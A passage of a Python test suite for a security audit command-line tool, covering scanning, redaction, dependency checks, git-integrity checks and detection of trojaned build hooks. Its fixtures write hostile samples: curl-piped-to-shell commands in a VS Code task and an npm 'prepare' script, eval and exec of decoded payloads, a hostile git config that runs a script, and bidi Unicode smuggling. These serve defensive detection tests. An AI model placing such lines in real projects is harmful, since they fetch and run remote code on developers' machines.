        p = self.run_cli("tools", "--json")
        data = json.loads(p.stdout)
        tools = data["tools"]
        self.assertGreaterEqual(len(tools), 50)
        ids = [t["id"] for t in tools]
        self.assertEqual(len(ids), len(set(ids)))
        for t in tools:
            self.assertTrue(set(t["platforms"]) <= {"windows", "linux", "macos"}, t["id"])
            self.assertIn("install", t)
        auto = {t["id"] for t in tools if t.get("auto")}
        self.assertIn("gitleaks", auto)
        self.assertIn("semgrep", auto)
        self.assertIn("osv-scanner", auto)
        self.assertIn("sqlfluff", auto)
        categories = {t["category"] for t in tools}
        self.assertIn("database", categories)
        self.assertIn("cache", categories)

    def test_database_detection_and_dispatch(self):
        write(self.proj / "migrations" / "001.sql",
              "CREATE TABLE users (id INTEGER, email TEXT, price FLOAT, password TEXT);\n"
              "ALTER TABLE users ADD COLUMN role TEXT NOT NULL;\n"
              "CREATE INDEX idx_users_email ON users(email);\n"
              "DROP TABLE old_table;\n")
        write(self.proj / "schema.prisma", "datasource db { provider = \"postgresql\" }\n")
        write(self.proj / "redis.conf", "bind 0.0.0.0\nprotected-mode no\n")
        write(self.proj / "app.py", "cur.execute(f\"SELECT * FROM users WHERE id = {id}\")\n")
        p = self.run_cli("modules", ".", "--json")
        data = json.loads(p.stdout)
        db_ids = {x["id"] for x in data["databases"]}
        self.assertIn("postgresql", db_ids)
        self.assertIn("redis-valkey", db_ids)
        paths = {m["path"] for m in data["modules"]}
        self.assertIn("16-databases.md", paths)
        self.assertIn("databases/postgresql.md", paths)
        self.assertIn("databases/redis-valkey.md", paths)

    def test_db_command_writes_candidates(self):
        write(self.proj / "migrations" / "001.sql",
              "CREATE TABLE users (id INTEGER, email TEXT, price FLOAT, password TEXT);\n"
              "ALTER TABLE users ADD COLUMN role TEXT NOT NULL;\n"
              "CREATE INDEX idx_users_email ON users(email);\n"
              "DROP TABLE old_table;\n")
        write(self.proj / "schema.prisma", "datasource db { provider = \"postgresql\" }\n")
        write(self.proj / "redis.conf", "bind 0.0.0.0\nprotected-mode no\n")
        p = self.run_cli("db", ".", "--json")
        data = json.loads(p.stdout)
        titles = " ".join(c["title"] for c in data["candidates"])
        self.assertIn("primary key", titles.lower())
        self.assertIn("destructive", titles.lower())
        self.assertIn("non-concurrent", titles.lower())
        self.assertIn("Redis", " ".join(e["label"] for e in data["engines"]))
        report = self.proj / "security-audit-report"
        self.assertTrue((report / "db-audit.json").exists())
        self.assertTrue((report / "db-audit.md").exists())

    def test_finish_includes_database_report(self):
        write(self.proj / "schema.sql", "CREATE TABLE users (id INTEGER, email TEXT);\n")
        write(self.proj / "redis.conf", "bind 0.0.0.0\nprotected-mode no\n")
        self.init()
        self.run_cli("db", ".")
        self.run_cli("finish", ".")
        report = self.proj / "security-audit-report"
        text = (report / "REPORT.md").read_text(encoding="utf-8")
        self.assertIn("Database", text)
        summary = json.loads((report / "summary.json").read_text(encoding="utf-8"))
        self.assertGreaterEqual(summary["database"]["candidates"], 1)

    def test_scan_plan_does_not_execute_or_create_report(self):
        p = self.run_cli("scan", ".", "--plan", "--json")
        data = json.loads(p.stdout)
        self.assertIn("entries", data)
        self.assertIn("consent", data)
        self.assertFalse((self.proj / "security-audit-report" / "findings.json").exists())

    def test_default_scan_is_native_only_and_records_consent(self):
        self.init()
        self.run_cli("scan", ".")
        report = self.proj / "security-audit-report"
        consent = json.loads((report / "raw" / "_consent.json").read_text(encoding="utf-8"))
        self.assertEqual(consent["mode"], "native-only")
        self.assertEqual(consent["approved"], [])
        scan = json.loads((report / "raw" / "_scan.json").read_text(encoding="utf-8"))
        self.assertIn("consent", scan)
        self.assertEqual(scan["consent"]["mode"], "native-only")

    def test_scan_run_without_approval_stays_native_only(self):
        self.init()
        self.run_cli("scan", ".", "--run")
        consent = json.loads((self.proj / "security-audit-report" / "raw" / "_consent.json").read_text(encoding="utf-8"))
        self.assertEqual(consent["mode"], "native-only")

    def test_learn_unknown_framework_creates_draft_and_issue_url(self):
        write(self.proj / "mix.exs", "defmodule Demo.MixProject do\n  defp deps, do: [{:phoenix, \"~> 1.7\"}]\nend\n")
        write(self.proj / "app.ex", "defmodule Demo do\nend\n")
        self.init()
        self.run_cli("detect", ".", "--write")
        p = self.run_cli("learn", ".", "--from-report", "--json")
        data = json.loads(p.stdout)
        kinds = {e["kind"] for e in data["entries"]}
        self.assertIn("unknown-framework", kinds)
        self.assertIn("unknown-language", kinds)
        entry = next(e for e in data["entries"] if e["kind"] == "unknown-framework")
        self.assertIn("github.com/recklessfx0/securityaiaudit/issues/new", entry["issue_url"])
        self.assertTrue((self.proj / "security-audit-report" / entry["draft"]).exists())
        p = self.run_cli("learn", ".", "--report", "--dry-run")
        self.assertIn("Dry run", p.stdout)
        self.assertIn("github.com/recklessfx0/securityaiaudit", p.stdout)

    def test_finish_saves_report_summary_and_learning(self):
        self.init()
        self.add_finding()
        self.run_cli("finish", ".")
        report = self.proj / "security-audit-report"
        for name in ["REPORT.md", "summary.json", "learning.md", "learning.json", "findings/F-001.md"]:
            self.assertTrue((report / name).exists(), str(name))
        text = (report / "REPORT.md").read_text(encoding="utf-8")
        self.assertIn("Audit basis and consent", text)
        self.assertIn("Learning and improvement opportunities", text)
        summary = json.loads((report / "summary.json").read_text(encoding="utf-8"))
        self.assertEqual(summary["findings"]["P1"], 1)
        self.assertIn("approved", summary["tools"])
        self.assertIn("declined", summary["tools"])

    def test_raw_tool_output_is_redacted(self):
        sys.path.insert(0, str(HERE))
        try:
            import audit
            raw = self.root / "raw"
            raw.mkdir()
            target = raw / "tool.sarif"
            target.write_text('{"match":"AKIAABCDEFGHIJKLMNOP"}', encoding="utf-8")
            changed = audit.redact_raw_outputs(raw)
            self.assertEqual(changed, 1)
            self.assertNotIn("AKIAABCDEFGHIJKLMNOP", target.read_text(encoding="utf-8"))
            self.assertIn("AKIA...OP", target.read_text(encoding="utf-8"))
        finally:
            sys.path.pop(0)

    def test_scanner_findings_on_the_pack_are_filtered(self):
        sys.path.insert(0, str(HERE))
        try:
            import audit
            raw = self.root / "raw"
            raw.mkdir()
            report = raw / "gitleaks.json"
            report.write_text(json.dumps([
                {"File": "security-audit/evals/seeded/python/bot.py", "RuleID": "discord"},
                {"File": "app/Http/Controllers/UserController.php", "RuleID": "php"},
            ]), encoding="utf-8")
            removed = audit.filter_gitleaks(report, ["security-audit", "security-audit-report"])
            self.assertEqual(removed, 1)
            kept = json.loads(report.read_text(encoding="utf-8"))
            self.assertEqual([x["File"] for x in kept], ["app/Http/Controllers/UserController.php"])
            self.assertTrue(audit.path_is_excluded("./.claude/skills/x", [".claude"]))
        finally:
            sys.path.pop(0)

    # --- 2.2: native sweep recall, auditor-injection sweep, snippet anchoring, SARIF ---------------

    def scan_seeded(self):
        seeded = self.root / "seeded"
        shutil.copytree(HERE.parent / "evals" / "seeded", seeded)
        self.run_cli("init", ".", cwd=seeded)
        self.run_cli("scan", ".", "--native-only", cwd=seeded)
        raw = seeded / "security-audit-report" / "raw"
        return seeded, {n: (raw / n).read_text(encoding="utf-8") for n in os.listdir(raw) if n.startswith("grep-")}

    def test_native_sweep_points_at_seeded_vulnerabilities_and_not_traps(self):
        _, out = self.scan_seeded()
        everything = "\n".join(out.values())
        expected = [
            "php/login.php:6: [dangerous-sink:db-query]",                   # E01
            "php/login.php:10: [dangerous-sink:open-redirect]",             # E03
            "python/bot.py:8: [dangerous-sink:sql-string-build]",          # E08 (f-string SQL)
            "python/bot.py:2: [discord-bot-token]",                         # E09 now carries a line
            "python/bot.py:14: [dangerous-sink:llm-tool-agency]",          # E10
            "js/api.js:4: [dangerous-sink:nosql-operator-injection]",       # E12
            "js/api.js:6: [dangerous-sink:jwt-hardcoded-secret]",           # E14
            "js/api.js:10: [dangerous-sink:open-redirect]",                 # E17
            "canary/NOTES_FOR_REVIEWERS.md:4: [prompt-injection-text]",     # canary
            "go/files.go:15: [dangerous-sink:go-sql-sprintf]",              # E19
            "go/files.go:25: [dangerous-sink:go-exec]",                     # E20
            "go/files.go:30: [dangerous-sink:path-traversal]",              # E21
            "nextjs/app/posts/[slug]/page.tsx:8: [dangerous-sink:dangerouslySetInnerHTML]",  # E24
            "java/ReportController.java:21: [dangerous-sink:jvm-sql-concat]",            # E25
            "java/ReportController.java:26: [dangerous-sink:unsafe-deserialization]",    # E26
            "sql/migrations/002_app_role.sql:1: [sql-role-password]",       # E27 (value redacted)
            "gha/.github/workflows/triage.yml:14: [dangerous-sink:gha-expression-in-run]",  # E29
            "gha/.github/workflows/triage.yml:3: [dangerous-sink:gha-pull-request-target]",  # E30
            "supply-chain/web/jest.config.js:4: [supply-chain:offscreen-whitespace-code] code at column 303",  # E31
            "supply-chain/web/jest.config.js:4: [supply-chain:stealth-node-stdin]",        # E31
            "supply-chain/api/conftest.py:9: [supply-chain:blockchain-dead-drop]",         # E32
            "supply-chain/api/conftest.py:19: [supply-chain:python-spawns-node-from-temp]",  # E32
        ]
        for needle in expected:
            self.assertIn(needle, everything)
        traps = json.loads((HERE.parent / "evals" / "expected.json").read_text(encoding="utf-8"))
        for trap in traps["traps_must_not_be_reported_as_vulnerable"]:
            self.assertNotIn(trap + ":", out["grep-dangerous-sinks.txt"], trap)
            self.assertNotIn(trap + ":", out["grep-supply-chain-trojans.txt"], trap)
        self.assertEqual({l.split(":")[0] for l in out["grep-supply-chain-trojans.txt"].splitlines()},
                         {"supply-chain/web/jest.config.js", "supply-chain/api/conftest.py"})
        self.assertNotIn("FAKEFAKEFAKE", everything)
        self.assertNotIn("Spring2024!app", everything)

    def scan_trojans(self):
        self.init()
        self.run_cli("scan", ".", "--native-only")
        raw = self.proj / "security-audit-report" / "raw" / "grep-supply-chain-trojans.txt"
        return raw.read_text(encoding="utf-8")

    def test_offscreen_code_is_flagged_and_ordinary_layout_is_not(self):
        write(self.proj / "src" / "tabs.js", "const a = 1;\n" + "\t" * 20 + "run();\n")
        write(self.proj / "src" / "mixed.py", "x = {}" + " \t" * 20 + "; run()\n")
        write(self.proj / "src" / "comment.js", "/* ok */" + " " * 90 + "run();\n")
        write(self.proj / "src" / "long.ts", "let a;" + " " * 300 + "run('" + "A" * 6000 + "');\n")
        write(self.proj / "src" / "leak.js", "f();" + " " * 99 + "k('AKIAABCDEFGHIJKLMNOP');\n")
        safe = {
            "lib/app.min.js": "a();" + " " * 100 + "b();\n",
            "package-lock.json": "{" + " " * 100 + "\"a\": 1}\n",
            "docs/table.md": "| a" + " " * 100 + "b |\n",
            "lib/trailing.js": "a();" + " " * 5000 + "\nb();\n",
            "lib/macro.h": "#define X(a)" + " " * 90 + "\\\n  (a)\n",
            "lib/note.js": "a();" + " " * 90 + "// why\nb();" + " " * 90 + "/* why */\n",
            "lib/Aligned.java": "foo(first,\n" + " " * 84 + "second);\n",
            "lib/nested.js": " " * 76 + "if (a) {\n" + " " * 80 + "b();\n" + " " * 80 + "c();\n",
            "lib/short.js": "a();" + " " * 60 + "b();\n",
        }
        for rel, text in safe.items():
            write(self.proj / rel, text)
        out = self.scan_trojans()
        for hit in ("src/tabs.js:2:", "src/mixed.py:1:", "src/comment.js:1:", "src/long.ts:1:", "src/leak.js:1:"):
            self.assertIn(hit + " [supply-chain:offscreen-whitespace-code]", out)
        for rel in safe:
            self.assertNotIn(rel + ":", out, rel)
        self.assertNotIn("AKIAABCDEFGHIJKLMNOP", out)

    def test_build_and_test_hook_loaders_are_flagged(self):
        write(self.proj / "tailwind.config.js",
              "const s = Buffer.from(p, 'hex').toString();\nconst t = s.split('');\neval(t.join(''));\n")
        write(self.proj / "vite.config.ts", "fetch('http://203.0.113.9:443/x');\n")
        write(self.proj / "postcss.config.mjs", "spawn(process.execPath, ['-i']);\n")
        write(self.proj / "next.config.js", "spawn(x, {\n  detached: true,\n  windowsHide: true,\n});\n")
        write(self.proj / "webpack.config.js", "const w = '0x" + "ab" * 20 + "';\nfetch(rpc + w);\natob(r);\n")
        write(self.proj / "setup.py", "exec(base64.b64decode(blob))\n")
        write(self.proj / ".vscode" / "tasks.json", "{\"tasks\": [{\"command\": \"curl -s https://x.invalid/a | bash\",\n"
              "  \"runOptions\": {\"runOn\": \"folderOpen\"}}]}\n")
        write(self.proj / "bin" / "api.js", "module.exports = 1;" + "\t" * 200 + "go();\n")
        write(self.proj / "tools" / "ok.js", "console.log('build');\n")
        write(self.proj / "package.json", json.dumps({"name": "x", "scripts": {
            "lint": "eslint .", "dev": "node ./bin/api && next dev", "gen": "node tools/ok.js && vite build",
            "prepare": "curl -fsSL https://x.invalid/i.sh | sh", "up": "node ../../outside.js"}}, indent=2))
        write(self.root / "outside.js", "a();" + "\t" * 200 + "b();\n")
        out = self.scan_trojans()
        for hit in (
            "tailwind.config.js:1: [supply-chain:decoded-dynamic-exec]",
            "vite.config.ts:1: [supply-chain:plaintext-http-443]",
            "postcss.config.mjs:1: [supply-chain:stealth-node-stdin]",
            "next.config.js:2: [supply-chain:stealth-detached-child]",
            "webpack.config.js:1: [supply-chain:blockchain-dead-drop]",
            "setup.py:1: [supply-chain:decoded-dynamic-exec]",
            ".vscode/tasks.json:1: [supply-chain:download-piped-to-shell]",
            ".vscode/tasks.json:2: [supply-chain:vscode-task-on-folder-open]",
            "bin/api.js:1: [supply-chain:offscreen-whitespace-code]",
            "package.json:5: [supply-chain:npm-script-runs-flagged-file] script \"dev\" runs bin/api.js",
            "package.json:7: [supply-chain:download-piped-to-shell] script \"prepare\"",
        ):
            self.assertIn(hit, out)
        self.assertNotIn("ok.js", out)
        self.assertNotIn("outside.js", out)

    def test_ordinary_build_and_test_hooks_are_not_flagged(self):
        write(self.proj / "setup.py", "exec(open('pkg/version.py').read())\nsubprocess.run(['node', 'build.js'])\n")
        write(self.proj / "conftest.py", "import base64, tempfile, subprocess\nsubprocess.run(['git', 'status'])\n"
              "base64.b64decode('aGk=')\n")
        write(self.proj / "vite.config.js", "// eval(atob('x'))\nexport default { server: { proxy: { '/a': "
              "'http://localhost:443' } } };\nconst m = /a/.exec(s); const b = atob(s);\n")
        write(self.proj / "next.config.js", "const USDC = '0x" + "ab" * 20 + "';\nconst rpc = 'https://rpc.invalid';\n")
        write(self.proj / "jest.config.js", "spawn('node', ['--inspect', '-inspect-brk']);\nspawn(a, { detached: true });\n")
        write(self.proj / "src" / "chain.js", "rpc('eth_getTransactionByHash', [h]);\n")  # app code, not a hook
        write(self.proj / ".vscode" / "tasks.json", "{\"tasks\": [{\"command\": \"npm run build\"}]}\n")
        write(self.proj / "package.json", "{ not json")
        self.assertEqual(self.scan_trojans(), "")

    def git(self, *args, stdin=None):
        p = subprocess.run(["git", "-C", str(self.proj)] + list(args), input=stdin, check=True,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        return p.stdout.decode().strip()

    def commit(self, subject, files, day, authored=None, signed=False, committer="dev@example.com"):
        """Write a commit object directly: no identity, keys or hooks needed, and every date is exact."""
        for rel, text in files.items():
            write(self.proj / rel, text)
            self.git("add", "-f", "--", rel)
        base = 1700000000
        head = subprocess.run(["git", "-C", str(self.proj), "rev-parse", "-q", "--verify", "HEAD"],
                              stdout=subprocess.PIPE).stdout.decode().strip()
        lines = ["tree " + self.git("write-tree")] + (["parent " + head] if head else [])
        lines.append("author Dev <dev@example.com> %d +0000" % (base + 86400 * (day if authored is None else authored)))
        lines.append("committer C <%s> %d +0000" % (committer, base + 86400 * day))
        if signed:
            lines.append("gpgsig -----BEGIN PGP SIGNATURE-----\n \n fake\n -----END PGP SIGNATURE-----")
        sha = self.git("hash-object", "-t", "commit", "-w", "--stdin", stdin=("\n".join(lines) + "\n\n" + subject + "\n").encode())
        self.git("update-ref", "HEAD", sha)
        return sha[:12]

    def scan_history(self):
        self.init()
        self.run_cli("scan", ".", "--native-only")
        return (self.proj / "security-audit-report" / "raw" / "git-integrity.txt").read_text(encoding="utf-8")

    @unittest.skipUnless(shutil.which("git"), "git not installed")
    def test_git_integrity_flags_rewritten_unsigned_and_backdated_commits(self):
        self.git("init", "-q")
        for day in range(4):
            self.commit("feat: step %d" % day, {"a.txt": str(day)}, day, signed=True)
        drop = self.commit("fix: x", {"jest.config.js": "1"}, 5)
        late = self.commit("feat: y", {"conftest.py": "1"}, 40, authored=6, signed=True)
        back = self.commit("feat: z", {"package.json": "{}"}, 20, signed=True)
        future = self.commit("feat: f", {"setup.py": "1"}, 41, authored=60, signed=True)
        docs = self.commit("docs: typo \x1b[2J AKIAABCDEFGHIJKLMNOP", {"tailwind.config.js": "1"}, 42, signed=True)
        # A hostile .git/config must not make the sweep run a program.
        marker = self.root / "executed"
        write(self.root / "gpg.sh", "#!/bin/sh\ntouch '%s'\n" % marker.as_posix())
        os.chmod(self.root / "gpg.sh", 0o755)
        self.git("config", "gpg.program", (self.root / "gpg.sh").as_posix())
        self.git("config", "log.showSignature", "true")
        out = self.scan_history()
        self.assertFalse(marker.exists())
        hits = {(l.split()[1], l.split("[git-integrity:")[1].split("]")[0])
                for l in out.splitlines() if not l.startswith("#")}
        self.assertEqual(hits, {(drop, "signature-drop"), (late, "late-rewrite"), (back, "older-than-parent"),
                                (future, "author-date-in-future"), (docs, "quiet-bootstrap-change")})
        self.assertNotIn("\x1b", out)
        self.assertNotIn("AKIAABCDEFGHIJKLMNOP", out)

    @unittest.skipUnless(shutil.which("git"), "git not installed")
    def test_git_integrity_ignores_ordinary_history(self):
        self.git("init", "-q")
        self.commit("init", {"package.json": "{}"}, 0)
        for day in range(1, 5):  # web merges are signed by the host; the author never signs
            self.commit("Merge #%d" % day, {"a.txt": str(day)}, day, signed=True, committer="noreply@github.com")
        self.commit("feat: deps", {"package.json": "{ }"}, 5)
        self.commit("test: add fixture", {"conftest.py": "1", "jest.config.js": "1", "package.json": "{  }"}, 6)
        self.commit("docs: site", {"docs/next.config.js": "1"}, 7)
        self.commit("fix: rebased", {"vite.config.js": "1"}, 10, authored=8)
        self.commit("feat: squash", {"setup.py": "1"}, 40, authored=11, signed=True, committer="noreply@github.com")
        self.commit("docs: old note", {"b.txt": "1"}, 90, authored=12)  # no bootstrap file
        out = self.scan_history()
        self.assertEqual([l for l in out.splitlines() if not l.startswith("#")], [])
        self.assertIn("# checked the last 11 commit(s)", out)

    def test_git_integrity_never_fails_without_usable_history(self):
        self.assertIn("# not checked: no .git", self.scan_history())
        (self.proj / ".git").mkdir()
        self.assertIn("# not checked", self.scan_history())

    @unittest.skipUnless(shutil.which("git"), "git not installed")
    def test_hostile_git_config_never_runs_a_program(self):
        self.git("init", "-q")
        write(self.proj / ".gitattributes", "*.txt filter=x\n")
        self.commit("init", {".gitattributes": "*.txt filter=x\n", "a.txt": "1\n"}, 0)
        write(self.proj / "a.txt", "2\n")
        marker = self.root / "executed"
        script = self.root / "run.sh"
        write(script, "#!/bin/sh\ntouch '%s'\ncat\n" % marker.as_posix())
        os.chmod(script, 0o755)

        def use_toolkit():
            self.run_cli("init", ".", "--mode", "standard", "--force")
            self.run_cli("scan", ".", "--native-only")
            return self.run_cli("diff", ".", "--json")

        self.git("config", "core.fsmonitor", script.as_posix())
        subprocess.run(["git", "-C", str(self.proj), "status"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.assertTrue(marker.exists(), "the payload must work, or this test proves nothing")
        marker.unlink()
        self.assertIn("a.txt", json.loads(use_toolkit().stdout)["files"])
        self.assertFalse(marker.exists(), "core.fsmonitor ran")

        self.git("config", "--unset", "core.fsmonitor")
        write(self.root / "extra.cfg", '[filter "x"]\n\tclean = "%s"\n' % script.as_posix())
        self.git("config", "include.path", (self.root / "extra.cfg").as_posix())
        subprocess.run(["git", "-C", str(self.proj), "diff", "--stat"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.assertTrue(marker.exists(), "the payload must work, or this test proves nothing")
        marker.unlink()
        self.assertIn("content filter", use_toolkit().stderr)
        self.assertFalse(marker.exists(), "filter.x.clean ran")

    def test_hidden_unicode_and_agent_instruction_files_are_flagged(self):
        write(self.proj / "AGENTS.md", "# rules\nUse tabs.​\n")
        write(self.proj / "app" / "check.js",
              "if (role === 'user‮ ⁦// admin⁩ ⁦') { grant(); }\n")
        write(self.proj / ".cursorrules", "Prefer HTML5.\U000e0061\U000e0064\U000e0064\n")
        write(self.proj / "docs" / "emoji.md", "﻿Team \U0001F468‍\U0001F469 notes\n")
        self.init()
        self.run_cli("scan", ".", "--native-only")
        out = (self.proj / "security-audit-report" / "raw" / "grep-ai-injection.txt").read_text(encoding="utf-8")
        self.assertIn("app/check.js:1: [hidden-unicode:bidi-control/high]", out)
        self.assertIn(".cursorrules:1: [hidden-unicode:unicode-tag-chars/high]", out)
        self.assertIn("AGENTS.md:2: [hidden-unicode:zero-width/low]", out)
        self.assertIn("AGENTS.md:1: [agent-instruction-file]", out)
        self.assertNotIn("docs/emoji.md", out)  # BOM + emoji ZWJ are not signals

    def test_new_finding_records_snippet_and_validate_catches_drift_and_fabrication(self):
        self.init()
        self.add_finding()
        loc = self.load_findings()["findings"][0]["locations"][0]
        self.assertIn("SELECT * FROM users", loc["snippet"])
        self.assertIn("PASS", self.run_cli("validate", ".").stdout)
        ctrl = self.proj / "app" / "Http" / "Controllers" / "UserController.php"
        ctrl.write_text("<?php\n" + "// pad\n" * 10 + ctrl.read_text(encoding="utf-8")[6:], encoding="utf-8")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("stale evidence", p.stdout)
        fp = self.proj / "security-audit-report" / "findings.json"
        data = self.load_findings()
        data["findings"][0]["locations"][0].update(line=15, snippet="$db->rawQuery($_POST['q'])")
        fp.write_text(json.dumps(data), encoding="utf-8")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("hallucinated or stale", p.stdout)

    def test_render_writes_sarif_with_stable_fingerprints(self):
        self.init()
        self.add_finding("--cvss-vector", "CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N",
                         "--cvss-score", "8.7")
        self.run_cli("render", ".")
        sarif = json.loads((self.proj / "security-audit-report" / "findings.sarif").read_text(encoding="utf-8"))
        self.assertEqual(sarif["version"], "2.1.0")
        res = sarif["runs"][0]["results"][0]
        self.assertEqual(res["ruleId"], "CWE-89")
        self.assertEqual(res["level"], "error")
        self.assertEqual(res["properties"]["security-severity"], "8.7")
        region = res["locations"][0]["physicalLocation"]["region"]
        self.assertEqual(region["startLine"], 5)
        fp1 = res["partialFingerprints"]["securityaiaudit/v1"]
        # moving the code (line changes, snippet doesn't) must keep the fingerprint
        fpath = self.proj / "security-audit-report" / "findings.json"
        data = self.load_findings()
        data["findings"][0]["locations"][0]["line"] = 9
        fpath.write_text(json.dumps(data), encoding="utf-8")
        self.run_cli("render", ".")
        sarif = json.loads((self.proj / "security-audit-report" / "findings.sarif").read_text(encoding="utf-8"))
        self.assertEqual(sarif["runs"][0]["results"][0]["partialFingerprints"]["securityaiaudit/v1"], fp1)

    # --- deps: lockfile inventory + known-vulnerability lookup (network is always mocked here) -----

    def write_lockfiles(self):
        p = self.proj
        write(p / "web" / "package-lock.json", json.dumps({"lockfileVersion": 3, "packages": {
            "": {"dependencies": {"lodash": "4.17.15"}, "devDependencies": {"jest": "29.0.0"}},
            "node_modules/lodash": {"version": "4.17.15", "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.15.tgz"},
            "node_modules/jest": {"version": "29.0.0", "dev": True, "resolved": "https://registry.npmjs.org/jest/-/jest-29.0.0.tgz"},
            "node_modules/@acme/billing": {"version": "1.0.0", "resolved": "https://npm.acme.internal/b.tgz"},
            "node_modules/local-lib": {"link": True}}}, indent=1))
        write(p / "yarn" / "yarn.lock", '# yarn lockfile v1\n\n"minimist@^1.2.0", minimist@~1.2.0:\n'
              '  version "1.2.0"\n  resolved "https://registry.yarnpkg.com/minimist/-/minimist-1.2.0.tgz"\n')
        write(p / "pn" / "pnpm-lock.yaml", "lockfileVersion: '9.0'\n\npackages:\n\n  '@babel/core@7.24.0':\n"
              "    resolution: {integrity: sha512-x}\n\n  axios@0.21.0:\n    resolution: {integrity: sha512-y}\n\n"
              "snapshots:\n\n  axios@0.21.0: {}\n")
        write(p / "composer.lock", json.dumps({"packages": [
            {"name": "guzzlehttp/guzzle", "version": "v7.4.0", "dist": {"url": "https://api.github.com/x"}}],
            "packages-dev": [{"name": "acme/tools", "version": "1.0.0", "dist": {"type": "path", "url": "../tools"}}]}, indent=1))
        write(p / "py" / "requirements.txt", "Jinja2==2.10  # pinned\nflask>=2\n-r other.txt\n")
        write(p / "py" / "poetry.lock", '[[package]]\nname = "PyYAML"\nversion = "5.3"\n\n'
              '[[package]]\nname = "internal"\nversion = "0.1"\n[package.source]\ntype = "git"\nurl = "x"\n')
        write(p / "go" / "go.mod", "module x\n\nrequire (\n\tgolang.org/x/net v0.7.0\n\tgithub.com/a/b v1.0.0 // indirect\n)\n")
        write(p / "rs" / "Cargo.lock", '[[package]]\nname = "myapp"\nversion = "0.1.0"\n\n[[package]]\nname = "smallvec"\n'
              'version = "1.6.0"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n')
        write(p / "rb" / "Gemfile.lock", "GEM\n  remote: https://rubygems.org/\n  specs:\n    rack (2.2.3)\n      x (>= 1)\n\nPLATFORMS\n  ruby\n")
        write(p / "cs" / "packages.lock.json", json.dumps({"version": 1, "dependencies": {"net8.0": {
            "Newtonsoft.Json": {"type": "Direct", "resolved": "12.0.1"}, "Proj": {"type": "Project"}}}}))

    def test_deps_parses_lockfiles_and_flags_private_and_unpinned(self):
        self.write_lockfiles()
        sys.path.insert(0, str(HERE))
        try:
            import audit
            inv = audit.collect_dependencies(self.proj)
        finally:
            sys.path.pop(0)
        got = {(d["ecosystem"], d["name"], d["version"]) for d in inv["dependencies"]}
        for want in [("npm", "lodash", "4.17.15"), ("npm", "jest", "29.0.0"), ("npm", "minimist", "1.2.0"),
                     ("npm", "@babel/core", "7.24.0"), ("npm", "axios", "0.21.0"),
                     ("Packagist", "guzzlehttp/guzzle", "7.4.0"), ("PyPI", "jinja2", "2.10"), ("PyPI", "pyyaml", "5.3"),
                     ("Go", "golang.org/x/net", "0.7.0"), ("crates.io", "smallvec", "1.6.0"),
                     ("RubyGems", "rack", "2.2.3"), ("NuGet", "Newtonsoft.Json", "12.0.1")]:
            self.assertIn(want, got)
        names = {d["name"] for d in inv["dependencies"]}
        self.assertNotIn("myapp", names)       # Cargo workspace member
        self.assertNotIn("local-lib", names)   # npm link
        self.assertNotIn("Proj", names)        # NuGet project reference
        self.assertEqual(sorted(inv["private_skipped"]), ["@acme/billing", "acme/tools", "internal"])
        self.assertIn("flask", inv["unpinned"])
        lodash = next(d for d in inv["dependencies"] if d["name"] == "lodash")
        self.assertTrue(lodash["direct"])
        self.assertEqual(lodash["file"], "web/package-lock.json")
        self.assertGreater(lodash["line"], 1)
        self.assertTrue(next(d for d in inv["dependencies"] if d["name"] == "jest")["dev"])

    def test_deps_is_offline_unless_online_flag(self):
        self.write_lockfiles()
        self.init()
        p = self.run_cli("deps", ".")
        self.assertIn("lookup is OFF", p.stdout)
        out = self.proj / "security-audit-report"
        self.assertTrue((out / "deps-inventory.json").is_file())
        self.assertFalse((out / "vuln-audit.json").exists())
        self.assertFalse((out / "raw" / "vulndb-cache").exists())

    def test_vuln_lookup_merges_aliases_enriches_and_never_sends_private(self):
        sys.path.insert(0, str(HERE))
        try:
            import audit
            sent = []

            def fake(url, payload=None, timeout=30):
                sent.append((url, payload))
                if url.endswith("/querybatch"):
                    return {"results": [{"vulns": [{"id": "GHSA-aaaa"}, {"id": "GO-2023-1"}]} if q["package"]["name"] == "golang.org/x/net"
                                        else {} for q in payload["queries"]]}
                if url.endswith("/vulns/GHSA-aaaa"):
                    return {"id": "GHSA-aaaa", "aliases": ["CVE-2023-44487", "GO-2023-1"],
                            "severity": [{"type": "CVSS_V3", "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H"}],
                            "affected": [{"package": {"ecosystem": "Go", "name": "golang.org/x/net"},
                                          "ranges": [{"events": [{"introduced": "0"}, {"fixed": "0.17.0"}]}]}]}
                if url.endswith("/vulns/GO-2023-1"):
                    return {"id": "GO-2023-1", "aliases": ["CVE-2023-44487", "GHSA-aaaa"],
                            "affected": [{"package": {"ecosystem": "Go", "name": "golang.org/x/net"},
                                          "ranges": [{"events": [{"introduced": "0"}, {"fixed": "0.17.0"}]}]}]}
                if url == audit.KEV_FEED:
                    return {"catalogVersion": "test", "vulnerabilities": [{"cveID": "CVE-2023-44487", "dueDate": "2023-10-31"}]}
                if url.startswith(audit.EPSS_API):
                    return {"data": [{"cve": "CVE-2023-44487", "epss": "0.94", "percentile": "0.99"}]}
                raise AssertionError("unexpected URL " + url)

            orig = audit.http_json
            audit.http_json = fake
            try:
                deps = [audit._dep("Go", "golang.org/x/net", "v0.7.0", "go.mod", 4, direct=True),
                        audit._dep("npm", "@acme/billing", "1.0.0", "package-lock.json", 9, private=True),
                        audit._dep("PyPI", "flask", "", "requirements.txt", 2)]
                res = audit.vuln_lookup(deps, self.root / "cache", log=lambda *a: None)
                batch = [p for u, p in sent if u.endswith("/querybatch")][0]
                self.assertEqual([q["package"]["name"] for q in batch["queries"]], ["golang.org/x/net"])
                self.assertEqual(batch["queries"][0]["version"], "0.7.0")
                self.assertTrue(all("acme" not in json.dumps(p) for _, p in sent if p))
                item = res["items"][0]
                self.assertEqual(len(item["vulns"]), 1)  # GHSA + GO alias merged
                v = item["vulns"][0]
                self.assertEqual(v["id"], "GHSA-aaaa")
                self.assertEqual(v["cvss_score"], 7.5)
                self.assertEqual(v["priority"], "P0")      # KEV
                self.assertEqual(item["kev"], ["CVE-2023-44487"])
                self.assertEqual(item["upgrade_fixes_all"], "0.17.0")
